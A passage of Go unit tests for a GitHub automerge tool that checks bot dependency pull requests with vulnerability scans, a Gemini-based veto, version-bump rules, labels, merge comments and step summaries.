	if err := extractBaseTree(ctx, repoDir, "HEAD", destDir); err != nil {
		t.Fatalf("extractBaseTree() failed: %v", err)
	}

	extractedPath := filepath.Join(destDir, "sample.txt")
	content, err := os.ReadFile(extractedPath)
	if err != nil {
		t.Fatalf("expected sample.txt in extracted tree: %v", err)
	}
	if string(content) != "original content\n" {
		t.Errorf("expected %q, got %q", "original content\n", string(content))
	}

	// Verify empty diff apply succeeds without modifying files
	if err := applyPatch(ctx, destDir, ""); err != nil {
		t.Errorf("applyPatch() with empty diff failed: %v", err)
	}

	// Verify non-empty diff apply modifies the target file
	patch := "diff --git a/sample.txt b/sample.txt\n--- a/sample.txt\n+++ b/sample.txt\n@@ -1 +1 @@\n-original content\n+patched content\n"
	if err := applyPatch(ctx, destDir, patch); err != nil {
		t.Fatalf("applyPatch() with patch failed: %v", err)
	}

	patchedContent, err := os.ReadFile(extractedPath)
	if err != nil {
		t.Fatalf("failed to read patched sample.txt: %v", err)
	}
	if string(patchedContent) != "patched content\n" {
		t.Errorf("expected %q, got %q", "patched content\n", string(patchedContent))
	}
}

func TestResolveOSVConfigIgnoresPatchedTree(t *testing.T) {
	baseDir := t.TempDir()
	patchedDir := t.TempDir()

	// Untrusted PR adds osv-scanner.toml in patchedDir, while baseDir has none.
	untrustedConfig := filepath.Join(patchedDir, "osv-scanner.toml")
	if err := os.WriteFile(untrustedConfig, []byte("[[IgnoredVulns]]\nid = \"GHSA-0000-0000-0000\"\n"), 0o600); err != nil {
		t.Fatalf("failed to write untrusted config: %v", err)
	}

	resolved := resolveOSVConfig(baseDir)
	if resolved != "" {
		t.Fatalf("expected empty config when baseDir has no osv-scanner.toml, got %q", resolved)
	}

	argsWithoutBaseConfig := buildOSVScannerArgs(patchedDir, resolved)
	if !slices.Contains(argsWithoutBaseConfig, "--allow-no-lockfiles") {
		t.Errorf("expected --allow-no-lockfiles in args, got %v", argsWithoutBaseConfig)
	}
	if !slices.Contains(argsWithoutBaseConfig, "--all-packages") {
		t.Errorf("expected --all-packages in args, got %v", argsWithoutBaseConfig)
	}
	if !slices.Contains(argsWithoutBaseConfig, "--config="+os.DevNull) {
		t.Errorf("expected --config=%s when baseDir has no config, got %v", os.DevNull, argsWithoutBaseConfig)
	}
	if slices.Contains(argsWithoutBaseConfig, "--config="+untrustedConfig) {
		t.Errorf("must not use untrusted config from patchedDir: %v", argsWithoutBaseConfig)
	}

	// When baseDir has osv-scanner.toml, scanning patchedDir must still pass baseDir's config.
	trustedConfig := filepath.Join(baseDir, "osv-scanner.toml")
	if err := os.WriteFile(trustedConfig, []byte("# trusted\n"), 0o600); err != nil {
		t.Fatalf("failed to write trusted config: %v", err)
	}
	resolvedTrusted := resolveOSVConfig(baseDir)
	if resolvedTrusted != trustedConfig {
		t.Fatalf("expected %q, got %q", trustedConfig, resolvedTrusted)
	}

	argsWithBaseConfig := buildOSVScannerArgs(patchedDir, resolvedTrusted)
	if !slices.Contains(argsWithBaseConfig, "--allow-no-lockfiles") {
		t.Errorf("expected --allow-no-lockfiles in args, got %v", argsWithBaseConfig)
	}
	if !slices.Contains(argsWithBaseConfig, "--all-packages") {
		t.Errorf("expected --all-packages in args, got %v", argsWithBaseConfig)
	}
	if !slices.Contains(argsWithBaseConfig, "--config="+trustedConfig) {
		t.Errorf("expected --config=%s when scanning patchedDir, got %v", trustedConfig, argsWithBaseConfig)
	}
}

func TestExecuteVulnerabilityScan(t *testing.T) {
	tmpDir := t.TempDir()
	summaryFile := filepath.Join(tmpDir, "step_summary.md")
	t.Setenv("GITHUB_STEP_SUMMARY", summaryFile)

	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}

	prs := []PullRequest{
		{
			Number:            401,
			Title:             "Clean dependency update",
			Body:              validRenovateBody,
			Author:            Author{Login: "app/renovate"},
			HeadRefOID:        "sha401",
			BaseRefName:       "main",
			Mergeable:         "MERGEABLE",
			StatusCheckRollup: validChecks,
		},
		{
			Number:            402,
			Title:             "Vulnerable dependency update",
			Body:              validRenovateBody,
			Author:            Author{Login: "app/renovate"},
			HeadRefOID:        "sha402",
			BaseRefName:       "main",
			Mergeable:         "MERGEABLE",
			StatusCheckRollup: validChecks,
		},
		{
			Number:            403,
			Title:             "Scanner error update",
			Body:              validRenovateBody,
			Author:            Author{Login: "app/renovate"},
			HeadRefOID:        "sha403",
			BaseRefName:       "main",
			Mergeable:         "MERGEABLE",
			StatusCheckRollup: validChecks,
		},
		{
			Number:            404,
			Title:             "No lockfile update",
			Body:              validRenovateBody,
			Author:            Author{Login: "app/renovate"},
			HeadRefOID:        "sha404",
			BaseRefName:       "main",
			Mergeable:         "MERGEABLE",
			StatusCheckRollup: validChecks,
		},
	}

	runner := &mockRunner{
		prs: prs,
	}

	vulnScanner := &mockVulnScanner{
		scans: map[int]mockVulnDecision{
			401: {Veto: false, Reason: "no new vulnerabilities"},
			402: {Veto: true, Reason: "new vulnerability: GHSA-1234"},
			404: {Skipped: true, Reason: "skipped (no supported lockfiles found)"},
		},
		scanErrs: map[int]error{
			403: errors.New("simulated scanner failure"),
		},
	}

	reviewer := &mockReviewer{}

	cfg := &Config{
		AllowedBots:  defaultAllowedBots,
		MergeMethod:  "squash",
		LLMVeto:      true,
		GeminiAPIKey: "dummy-key",
		GeminiModel:  "gemini-flash-latest",
		OSVScanner:   true,
		Reviewer:     "kachick",
	}

	err := execute(context.Background(), cfg, runner, reviewer, vulnScanner, workflowmeta.Metadata{})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	// 401: pass (both vuln scan & reviewer pass -> merged)
	// 402: vetoed by vuln scan (reviewer must NOT be called -> tokens saved)
	// 403: scanner error -> skipped gracefully
	// 404: vuln scan skipped (no lockfiles) & reviewer pass -> merged
	expectedMerged := []int{401, 404}
	if !slices.Equal(runner.mergedPRs, expectedMerged) {
		t.Errorf("expected merged PRs %v, got %v", expectedMerged, runner.mergedPRs)
	}

	// Vulnerability scanner called for all 4
	expectedVulnCalls := []int{401, 402, 403, 404}
	if !slices.Equal(vulnScanner.calledOn, expectedVulnCalls) {
		t.Errorf("expected vuln scanner called on %v, got %v", expectedVulnCalls, vulnScanner.calledOn)
	}

	// Reviewer must only be called for 401 and 404 (402 was vetoed prior, 403 failed prior)
	expectedReviewerCalls := []int{401, 404}
	if got := reviewer.calledPRs(); !slices.Equal(got, expectedReviewerCalls) {
		t.Errorf("expected reviewer called on %v, got %v", expectedReviewerCalls, got)
	}

	// 404 merge comment must indicate intentional skip with :heavy_minus_sign:
	comment404 := strings.Join(runner.comments[404], "\n")
	expectedMarker := "- :heavy_minus_sign: Vulnerability scan (OSV-Scanner): skipped (no supported lockfiles found)"
	if !strings.Contains(comment404, expectedMarker) {
		t.Errorf("expected PR 404 comment to contain %q, got:\n%s", expectedMarker, comment404)
	}

	// 402 must be labeled with vetoLabelName and have requested changes review
	if !slices.Equal(runner.addedLabels[402], []string{vetoLabelName}) {
		t.Errorf("expected PR 402 to have veto label %v, got %v", []string{vetoLabelName}, runner.addedLabels[402])
	}
	if len(runner.requestedChanges[402]) != 1 {
		t.Fatalf("expected 1 requested changes review on PR 402, got %v", runner.requestedChanges[402])
	}
	if !strings.Contains(runner.requestedChanges[402][0], "Automerge was vetoed by vulnerability scan: new vulnerability: GHSA-1234.") {
		t.Errorf("expected PR 402 requested changes to contain vuln reason, got %q", runner.requestedChanges[402][0])
	}
	if !strings.Contains(runner.requestedChanges[402][0], "This review may block merging if the repository requires review approvals. If you still want to merge this pull request, please dismiss this review.") {
		t.Errorf("expected PR 402 requested changes to contain dismissal guidance, got %q", runner.requestedChanges[402][0])
	}
	if !slices.Equal(runner.requestedReviewers[402], []string{"kachick"}) {
		t.Errorf("expected PR 402 to have reviewer kachick, got %v", runner.requestedReviewers[402])
	}
	if len(runner.requestedReviewers[401]) != 0 {
		t.Errorf("expected no reviewer requested on merged PR 401, got %v", runner.requestedReviewers[401])
	}

	summaryBytes, err := os.ReadFile(summaryFile)
	if err != nil {
		t.Fatalf("failed to read step summary: %v", err)
	}
	summaryStr := string(summaryBytes)
	if !strings.Contains(summaryStr, "vulnerability scan failed: simulated scanner failure") {
		t.Errorf("expected summary to contain specific error reason, got:\n%s", summaryStr)
	}
}

func TestParseConfigOSVScanner(t *testing.T) {
	// Default is true
	cfg, err := parseConfig([]string{})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if !cfg.OSVScanner {
		t.Errorf("expected OSVScanner default to be true")
	}

	// CLI flag overrides to false
	cfgDisabled, err := parseConfig([]string{"--osv-scanner=false"})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if cfgDisabled.OSVScanner {
		t.Errorf("expected OSVScanner to be false with flag")
	}

	// Environment variable overrides
	t.Setenv("OSV_SCANNER", "false")
	cfgEnv, err := parseConfig([]string{})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if cfgEnv.OSVScanner {
		t.Errorf("expected OSVScanner to be false from env")
	}
}

func TestExecutePostsMergeComment(t *testing.T) {
	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}

	runner := &mockRunner{
		prs: []PullRequest{
			{
				Number:            501,
				Title:             "Merged PR",
				Body:              validRenovateBody,
				Author:            Author{Login: "app/renovate"},
				HeadRefOID:        "sha501",
				BaseRefName:       "main",
				Mergeable:         "MERGEABLE",
				StatusCheckRollup: validChecks,
			},
			{
				Number:            502,
				Title:             "Failed merge PR",
				Body:              validRenovateBody,
				Author:            Author{Login: "app/renovate"},
				HeadRefOID:        "sha502",
				BaseRefName:       "main",
				Mergeable:         "MERGEABLE",
				StatusCheckRollup: validChecks,
			},
		},
		mergeErrOn: map[int]error{
			502: errors.New("simulated merge conflict"),
		},
	}

	cfg := &Config{
		AllowedBots: defaultAllowedBots,
		MergeMethod: "squash",
		Reviewer:    "kachick",
	}

	meta := workflowmeta.Metadata{
		ServerURL:          "https://github.com",
		Repository:         "kachick/workflows",
		RunID:              "99999",
		WorkflowRepository: "kachick/workflows",
		WorkflowSHA:        "sha123",
		WorkflowFilePath:   ".github/workflows/reusable-automerge.yml",
	}

	err := execute(context.Background(), cfg, runner, nil, nil, meta)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	// 501 should have merge comment posted
	if len(runner.comments[501]) != 1 {
		t.Fatalf("expected 1 comment on PR 501, got %v", runner.comments[501])
	}
	if !strings.Contains(runner.comments[501][0], "Merged automatically.") {
		t.Errorf("expected comment on 501 to contain 'Merged automatically.', got %q", runner.comments[501][0])
	}
	if !strings.Contains(runner.comments[501][0], "Requirements for automerge:") {
		t.Errorf("expected comment on 501 to contain evaluation steps, got %q", runner.comments[501][0])
	}
	if !strings.Contains(runner.comments[501][0], meta.ProvenanceText("Merged automatically")) {
		t.Errorf("expected comment on 501 to contain provenance link, got %q", runner.comments[501][0])
	}

	// 502 failed to merge, so comment must NOT be posted
	if len(runner.comments[502]) != 0 {
		t.Errorf("expected no comments on PR 502, got %v", runner.comments[502])
	}
}

func TestExecuteLabelsBlockedPR(t *testing.T) {
	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}

	runner := &mockRunner{
		prs: []PullRequest{
			{
				Number:            601,
				Title:             "Bump actions/checkout from 3.0.0 to 4.0.0", // Dependabot major -> blocked
				Author:            Author{Login: "app/dependabot"},
				HeadRefOID:        "sha601",
				BaseRefName:       "main",
				Mergeable:         "MERGEABLE",
				StatusCheckRollup: validChecks,
			},
			{
				Number:            602,
				Title:             "Bump actions/checkout from 3.0.0 to 4.0.0", // Already blocked
				Author:            Author{Login: "app/dependabot"},
				Mergeable:         "MERGEABLE",
				StatusCheckRollup: validChecks,
				Labels:            []Label{{Name: blockedLabelName}},
			},
			{
				Number:            603,
				Title:             "Draft PR", // Transient skip -> must NOT be labeled
				Author:            Author{Login: "app/dependabot"},
				IsDraft:           true,
				Mergeable:         "MERGEABLE",
				StatusCheckRollup: validChecks,
			},
		},
	}

	cfg := &Config{
		AllowedBots: defaultAllowedBots,
		MergeMethod: "squash",
		Reviewer:    "kachick",
	}

	meta := workflowmeta.Metadata{
		ServerURL:          "https://github.com",
		Repository:         "kachick/workflows",
		RunID:              "99999",
		WorkflowRepository: "kachick/workflows",
		WorkflowSHA:        "sha123",
		WorkflowFilePath:   ".github/workflows/reusable-automerge.yml",
	}

	err := execute(context.Background(), cfg, runner, nil, nil, meta)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	// 601 must be labeled with automerge:blocked and have requested changes review
	if !slices.Equal(runner.addedLabels[601], []string{blockedLabelName}) {
		t.Errorf("expected PR 601 to have label %v, got %v", []string{blockedLabelName}, runner.addedLabels[601])
	}
	if !slices.Contains(runner.ensuredLabels, blockedLabelName) {
		t.Errorf("expected ensuredLabels to contain %q, got %v", blockedLabelName, runner.ensuredLabels)
	}
	if len(runner.requestedChanges[601]) != 1 {
		t.Fatalf("expected 1 requested changes review on PR 601, got %v", runner.requestedChanges[601])
	}
	if !strings.Contains(runner.requestedChanges[601][0], blockedLabelName) {
		t.Errorf("expected requested changes on 601 to mention %q, got %q", blockedLabelName, runner.requestedChanges[601][0])
	}
	if !strings.Contains(runner.requestedChanges[601][0], "Inspected by [actions/runs/99999]") {
		t.Errorf("expected requested changes on 601 to include provenance link, got %q", runner.requestedChanges[601][0])
	}
	if !strings.Contains(runner.requestedChanges[601][0], "This review may block merging if the repository requires review approvals. If you still want to merge this pull request, please dismiss this review.") {
		t.Errorf("expected requested changes on 601 to include dismissal guidance, got %q", runner.requestedChanges[601][0])
	}
	if !slices.Equal(runner.requestedReviewers[601], []string{"kachick"}) {
		t.Errorf("expected PR 601 to have reviewer kachick, got %v", runner.requestedReviewers[601])
	}

	// 602 was already labeled, so AddLabelToPR and RequestChangesPR must NOT be called again
	if len(runner.addedLabels[602]) != 0 {
		t.Errorf("expected no additional labels added to PR 602, got %v", runner.addedLabels[602])
	}
	if len(runner.requestedChanges[602]) != 0 {
		t.Errorf("expected no requested changes on PR 602, got %v", runner.requestedChanges[602])
	}
	if len(runner.requestedReviewers[602]) != 0 {
		t.Errorf("expected no requested reviewers on PR 602, got %v", runner.requestedReviewers[602])
	}

	// 603 is a draft, so it must NOT be labeled as blocked
	if len(runner.addedLabels[603]) != 0 {
		t.Errorf("expected no labels added to draft PR 603, got %v", runner.addedLabels[603])
	}
	if len(runner.requestedChanges[603]) != 0 {
		t.Errorf("expected no requested changes on draft PR 603, got %v", runner.requestedChanges[603])
	}
	if len(runner.requestedReviewers[603]) != 0 {
		t.Errorf("expected no requested reviewers on draft PR 603, got %v", runner.requestedReviewers[603])
	}
}

func TestBuildStepSummary(t *testing.T) {
	meta := workflowmeta.Metadata{
		ServerURL:  "https://github.com",
		Repository: "kachick/workflows",
	}

	t.Run("empty results", func(t *testing.T) {
		summary := buildStepSummary(nil, meta)
		expected := "### 🤖 Automerge Summary\n\nNo open pull requests found.\n"
		if summary != expected {
			t.Errorf("buildStepSummary() = %q, want %q", summary, expected)
		}
	})

	t.Run("formats rows correctly with links and escaped characters", func(t *testing.T) {
		results := []PRSummaryResult{
			{
				Number:     1,
				Title:      "Update foo | bar",
				Author:     "renovate[bot]",
				Action:     ActionMerged,
				Source:     SourceMerge,
				Reason:     "merged successfully",
				CommentURL: "https://github.com/kachick/workflows/pull/1#issuecomment-11111",
			},
			{
				Number:     2,
				Title:      "Major update",
				Author:     "dependabot[bot]",
				Action:     ActionBlocked,
				Source:     SourceVersionBump,
				Reason:     "major update (1.0 -> 2.0)",
				CommentURL: "https://github.com/kachick/workflows/pull/2#issuecomment-22222",
			},
			{
				Number:     3,
				Title:      "Vetoed update",
				Author:     "app/renovate",
				Action:     ActionVetoed,
				Source:     SourceLLMVeto,
				Reason:     "suspicious code",
				CommentURL: "https://github.com/kachick/workflows/pull/3#issuecomment-33333",
			},
			{
				Number: 4,
				Title:  "Pending checks",
				Author: "samuebot[bot]",
				Action: ActionSkipped,
				Source: SourceCI,
				Reason: "status check pending",
			},
			{
				Number: 5,
				Title:  "Human PR",
				Author: "kachick",
				Action: ActionSkipped,
				Source: SourceAuthor,
				Reason: "not in allowed bots",
			},
		}

		summary := buildStepSummary(results, meta)
		if !strings.Contains(summary, "| [#1](https://github.com/kachick/workflows/pull/1#issuecomment-11111) Update foo \\| bar | [renovate[bot]](https://github.com/apps/renovate) | ✅ Merged | Merge | merged successfully |") {
			t.Errorf("expected merged row with comment link in summary, got:\n%s", summary)
		}
		if !strings.Contains(summary, "| [#2](https://github.com/kachick/workflows/pull/2#issuecomment-22222) Major update | [dependabot[bot]](https://github.com/apps/dependabot) | ⚠️ Blocked | Version bump policy | major update (1.0 -> 2.0) |") {
			t.Errorf("expected blocked row with comment link in summary, got:\n%s", summary)
		}
		if !strings.Contains(summary, "| [#3](https://github.com/kachick/workflows/pull/3#issuecomment-33333) Vetoed update | [renovate[bot]](https://github.com/apps/renovate) | 🚫 Vetoed | LLM veto | suspicious code |") {
			t.Errorf("expected vetoed row with comment link in summary, got:\n%s", summary)
		}
		if !strings.Contains(summary, "| [#4](https://github.com/kachick/workflows/pull/4) Pending checks | [samuebot[bot]](https://github.com/apps/samuebot) | ⏭️ Skipped (transient) | CI | status check pending |") {
			t.Errorf("expected skipped row in summary, got:\n%s", summary)
		}
		if !strings.Contains(summary, "| [#5](https://github.com/kachick/workflows/pull/5) Human PR | @kachick | ⏭️ Skipped (transient) | Author | not in allowed bots |") {
			t.Errorf("expected human row in summary, got:\n%s", summary)
		}
		if !strings.Contains(summary, "#### Source Descriptions") {
			t.Errorf("expected source descriptions in summary, got:\n%s", summary)
		}
	})
}

func TestFormatEvaluationSteps(t *testing.T) {
	steps := []EvaluationStep{
		{Name: "Author is in allowed bots", Status: StepPassed, Details: "@dependabot[bot]"},
		{Name: "PR is not a draft", Status: StepPassed},
		{Name: "PR has no veto or block labels", Status: StepPassed},
		{Name: "GitHub mergeable state is clean", Status: StepPassed, Details: "MERGEABLE"},
		{Name: "All status checks completed successfully", Status: StepPassed, Details: "2/2 checks passed"},
		{Name: "Version bump policy", Status: StepFailed, Details: "disallowed dependabot bump: major update (1.0 -> 2.0)"},
		{Name: "Vulnerability scan (OSV-Scanner)", Status: StepSkipped},
		{Name: "LLM veto", Status: StepSkipped},
		{Name: "Merge PR", Status: StepSkipped},
	}

	formatted := formatEvaluationSteps(steps)
	expectedLines := []string{
		"Requirements for automerge:",
		"- :white_check_mark: Author is in allowed bots: @dependabot[bot]",
		"- :white_check_mark: PR is not a draft",
		"- :white_check_mark: PR has no veto or block labels",
		"- :white_check_mark: GitHub mergeable state is clean: MERGEABLE",
		"- :white_check_mark: All status checks completed successfully: 2/2 checks passed",
		"- :x: Version bump policy: disallowed dependabot bump: major update (1.0 -> 2.0)",
		"- :white_large_square: Vulnerability scan (OSV-Scanner)",
		"- :white_large_square: LLM veto",
		"- :white_large_square: Merge PR",
	}

	for _, line := range expectedLines {
		if !strings.Contains(formatted, line) {
			t.Errorf("formatEvaluationSteps() missing expected line %q, got:\n%s", line, formatted)
		}
	}
}

func TestDiffTouchesFlakeLock(t *testing.T) {
	tests := []struct {
		name     string
		diff     string
		expected bool
	}{
		{
			name:     "empty diff",
			diff:     "",
			expected: false,
		},
		{
			name: "diff touches go.mod only",
			diff: `diff --git a/go.mod b/go.mod
index 123..456 100644
--- a/go.mod
+++ b/go.mod
@@ -1 +1 @@
-foo
+bar
`,
			expected: false,
		},
		{
			name: "diff touches root flake.lock",
			diff: `diff --git a/flake.lock b/flake.lock
index 123..456 100644
--- a/flake.lock
+++ b/flake.lock
@@ -1 +1 @@
-old
+new
`,
			expected: true,
		},
		{
			name: "diff touches nested flake.lock",
			diff: `diff --git a/sub/flake.lock b/sub/flake.lock
index 123..456 100644
--- a/sub/flake.lock
+++ b/sub/flake.lock
`,
			expected: true,
		},
		{
			name: "flake.lock mentioned in commit message or content only",
			diff: `diff --git a/README.md b/README.md
--- a/README.md
+++ b/README.md
+See flake.lock for details
`,
			expected: false,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := diffTouchesFlakeLock(tt.diff)
			if got != tt.expected {
				t.Errorf("diffTouchesFlakeLock() = %v, want %v", got, tt.expected)
			}
		})
	}
}

func TestFormatAuthor(t *testing.T) {
	tests := []struct {
		input    string
		expected string
	}{
		{input: "app/samuebot", expected: "[samuebot[bot]](https://github.com/apps/samuebot)"},
		{input: "samuebot[bot]", expected: "[samuebot[bot]](https://github.com/apps/samuebot)"},
		{input: "app/renovate", expected: "[renovate[bot]](https://github.com/apps/renovate)"},
		{input: "renovate[bot]", expected: "[renovate[bot]](https://github.com/apps/renovate)"},
		{input: "app/dependabot", expected: "[dependabot[bot]](https://github.com/apps/dependabot)"},
		{input: "dependabot[bot]", expected: "[dependabot[bot]](https://github.com/apps/dependabot)"},
		{input: "kachick", expected: "@kachick"},
		{input: "", expected: ""},
	}

	for _, tt := range tests {
		got := formatAuthor(tt.input)
		if got != tt.expected {
			t.Errorf("formatAuthor(%q) = %q, want %q", tt.input, got, tt.expected)
		}
	}
}

func TestExecuteWritesStepSummary(t *testing.T) {
	tmpDir := t.TempDir()
	summaryFile := filepath.Join(tmpDir, "step_summary.md")
	t.Setenv("GITHUB_STEP_SUMMARY", summaryFile)

	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}

	runner := &mockRunner{
		prs: []PullRequest{
			{
				Number:            701,
				Title:             "Merged PR",
				Body:              validRenovateBody,
				Author:            Author{Login: "app/renovate"},
				HeadRefOID:        "sha701",
				BaseRefName:       "main",
				Mergeable:         "MERGEABLE",
				StatusCheckRollup: validChecks,
			},
		},
	}

	cfg := &Config{
		AllowedBots: defaultAllowedBots,
		MergeMethod: "squash",
		Reviewer:    "kachick",
	}

	meta := workflowmeta.Metadata{
		ServerURL:  "https://github.com",
		Repository: "kachick/workflows",
	}

	err := execute(context.Background(), cfg, runner, nil, nil, meta)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	content, err := os.ReadFile(summaryFile)
	if err != nil {
		t.Fatalf("failed to read step summary file: %v", err)
	}

	if !strings.Contains(string(content), "### 🤖 Automerge Summary") {
		t.Errorf("expected summary header, got: %s", string(content))
	}
	if !strings.Contains(string(content), "✅ Merged") {
		t.Errorf("expected merged icon in summary, got: %s", string(content))
	}
	if !strings.Contains(string(content), "[#701](https://github.com/kachick/workflows/pull/701#issuecomment-1)") {
		t.Errorf("expected comment link in summary, got: %s", string(content))
	}
}

func TestShouldRetryMergeable(t *testing.T) {
	basePR := PullRequest{
		Number:      100,
		Title:       "Bump test package",
		Author:      Author{Login: "app/renovate"},
		IsDraft:     false,
		Mergeable:   "UNKNOWN",
		Labels:      []Label{},
		BaseRefName: "main",
	}

	if !shouldRetryMergeable(basePR, defaultAllowedBots) {
		t.Errorf("expected shouldRetryMergeable to return true for valid bot PR")
	}

	draftPR := basePR
	draftPR.IsDraft = true
	if shouldRetryMergeable(draftPR, defaultAllowedBots) {
		t.Errorf("expected shouldRetryMergeable to return false for draft PR")
	}

	humanPR := basePR
	humanPR.Author.Login = "kachick"
	if shouldRetryMergeable(humanPR, defaultAllowedBots) {
		t.Errorf("expected shouldRetryMergeable to return false for human PR")
	}

	blockedPR := basePR
	blockedPR.Labels = []Label{{Name: blockedLabelName}}
	if shouldRetryMergeable(blockedPR, defaultAllowedBots) {
		t.Errorf("expected shouldRetryMergeable to return false for blocked PR")
	}

	vetoedPR := basePR
	vetoedPR.Labels = []Label{{Name: vetoLabelName}}
	if shouldRetryMergeable(vetoedPR, defaultAllowedBots) {
		t.Errorf("expected shouldRetryMergeable to return false for vetoed PR")
	}
}

func TestCheckVersionBumpFailClosed(t *testing.T) {
	cases := []struct {
		oldVer     string
		newVer     string
		disallowed bool
	}{
		{">=1.0.0 <2.0.0", ">=1.0.0 <3.0.0", true},
		{"1.x || 2.x", "1.x || 3.x", true},
		{"'~> 1.0'", "'~> 1.0', '>= 1.0.16'", true},
		{"'~> 3.7.8\"", "'~> 3.7.9\"", true},
		{`"'1.0.0'"`, `"'1.0.1'"`, true},
		{"''", "'1.0.0'", true},
		{`"1.92.2"`, `"1.92.3"`, false},
		{"", "v", true},
		{"abc", "abc", true},
		{"1.0.0", "1.2.3", false},
		{"0.4.0", "1.0.0", false},
		{"0.4.0", "2.0.0", true},
	}
	for _, tc := range cases {
		got, _ := checkVersionBump(tc.oldVer, tc.newVer)
		if got != tc.disallowed {
			t.Errorf("checkVersionBump(%q, %q) = %v, want %v", tc.oldVer, tc.newVer, got, tc.disallowed)
		}
	}
}

func TestCleanDependabotBodyNestedDetails(t *testing.T) {
	body := "Updates `foo` from 1.0.0 to 1.1.0\n<details><summary>Outer</summary><details><summary>Inner</summary>Updates `bar` from 1.0.0 to 2.0.0</details>Updates `baz` from 1.0.0 to 3.0.0</details>\n"
	cleaned := cleanDependabotBody(body)
	if strings.Contains(cleaned, "bar") || strings.Contains(cleaned, "baz") {
		t.Fatalf("nested <details> content leaked: %q", cleaned)
	}
	if !strings.Contains(cleaned, "Updates `foo`") {
		t.Fatalf("outer update line lost: %q", cleaned)
	}
}

func TestEvaluateGeminiReportFailClosed(t *testing.T) {
	for _, tc := range []struct {
		name     string
		report   geminiReviewReport
		wantVeto bool
	}{
		{"empty risk_level vetoes", geminiReviewReport{RiskLevel: "", Summary: "ok"}, true},
		{"unrecognized risk_level vetoes", geminiReviewReport{RiskLevel: "SEVERE", Summary: "bad"}, true},
		{"unrecognized finding severity vetoes", geminiReviewReport{RiskLevel: "LOW", Findings: []geminiFinding{{Severity: "EXTREME", Category: "sec", Description: "d"}}}, true},
		{"LOW risk passes", geminiReviewReport{RiskLevel: "LOW", Summary: "safe"}, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			veto, _ := evaluateGeminiReport(tc.report)
			if veto != tc.wantVeto {
				t.Errorf("evaluateGeminiReport(%+v) = %v, want %v", tc.report, veto, tc.wantVeto)
			}
		})
	}
}

func TestRetryMergeablePreservesResultOnFetchError(t *testing.T) {
	origInterval := mergeableRetryInterval
	mergeableRetryInterval = time.Millisecond
	t.Cleanup(func() { mergeableRetryInterval = origInterval })

	pr := PullRequest{
		Number:    99,
		Title:     "Bump foo",
		Body:      validRenovateBody,
		Author:    Author{Login: "app/renovate"},
		Mergeable: "UNKNOWN",
	}
	runner := &mockRunner{
		fetchPRErrOn: map[int]error{99: errors.New("api timeout")},
	}
	_, res := retryMergeable(context.Background(), runner, pr, defaultAllowedBots, "", workflowmeta.Metadata{})
	if res.Source != SourceMergeable || res.Reason == "" {
		t.Fatalf("expected SourceMergeable with reason on FetchPR error, got %+v", res)
	}
}

func TestDiffScanResultsTracksPackageAndID(t *testing.T) {
	base := &scanResult{
		findings: []scanFinding{{ID: "CVE-2026-0001", Package: "pkg-a", Version: "1.0.0"}},
	}
	pr := &scanResult{
		findings: []scanFinding{
			{ID: "CVE-2026-0001", Package: "pkg-a", Version: "1.0.0"},
			{ID: "CVE-2026-0001", Package: "pkg-b", Version: "2.0.0"},
		},
	}
	got := diffScanResults(base, pr)
	if len(got) != 1 || got[0] != "CVE-2026-0001 (pkg-b@2.0.0)" {
		t.Fatalf("expected new vulnerability in pkg-b, got %v", got)
	}
}

type failingLeakChecker struct{}

func (failingLeakChecker) Check(_ context.Context, _ string) error {
	return leakcheck.ErrLeakDetected
}

func TestPostRequestChangesSafeBlocksSecret(t *testing.T) {
	orig := outputLeakChecker
	outputLeakChecker = failingLeakChecker{}
	t.Cleanup(func() { outputLeakChecker = orig })

	runner := &mockRunner{}
	postRequestChangesSafe(context.Background(), runner, 1, "secret payload")
	if len(runner.requestedChanges[1]) != 0 {
		t.Fatalf("expected RequestChangesPR to be blocked when leakcheck fails")
	}
}

func TestExecuteRetriesUnknownMergeable(t *testing.T) {
	origInterval := mergeableRetryInterval
	mergeableRetryInterval = time.Millisecond
	defer func() {
		mergeableRetryInterval = origInterval
	}()

	validChecks := []StatusCheckItem{
		{Status: "COMPLETED", Conclusion: "SUCCESS"},
	}

	t.Run("succeeds when mergeable becomes MERGEABLE on retry", func(t *testing.T) {
		initialPR := PullRequest{
			Number:            801,
			Title:             "Bump foo from 1.0.0 to 1.1.0",
			Author:            Author{Login: "app/dependabot"},
			HeadRefOID:        "sha801",
			BaseRefName:       "main",
			IsDraft:           false,
			Mergeable:         "UNKNOWN",
			StatusCheckRollup: validChecks,
		}

		resolvedPR := initialPR
		resolvedPR.Mergeable = "MERGEABLE"

		runner := &mockRunner{
			prs: []PullRequest{initialPR},
			fetchPRResponses: map[int][]*PullRequest{
				801: {&resolvedPR},
			},
		}

		cfg := &Config{
			AllowedBots: defaultAllowedBots,
			MergeMethod: "squash",
		}
		meta := workflowmeta.Metadata{ServerURL: "https://github.com", Repository: "kachick/workflows"}

		if err := execute(context.Background(), cfg, runner, nil, nil, meta); err != nil {
			t.Fatalf("unexpected error: %v", err)
		}

		if len(runner.mergedPRs) != 1 || runner.mergedPRs[0] != 801 {
			t.Errorf("expected PR 801 to be merged after retry, got %v", runner.mergedPRs)
		}
		if runner.fetchPRCalls[801] != 2 {
			t.Errorf("expected 2 fetchPR calls (retry + pre-apply check), got %d", runner.fetchPRCalls[801])
		}
	})

	t.Run("skips when mergeable remains UNKNOWN after max retries", func(t *testing.T) {
		initialPR := PullRequest{
			Number:            802,
			Title:             "Bump foo from 1.0.0 to 1.1.0",
			Author:            Author{Login: "app/dependabot"},
			IsDraft:           false,
			Mergeable:         "UNKNOWN",
			StatusCheckRollup: validChecks,
		}

		runner := &mockRunner{
			prs: []PullRequest{initialPR},
			fetchPRResponses: map[int][]*PullRequest{
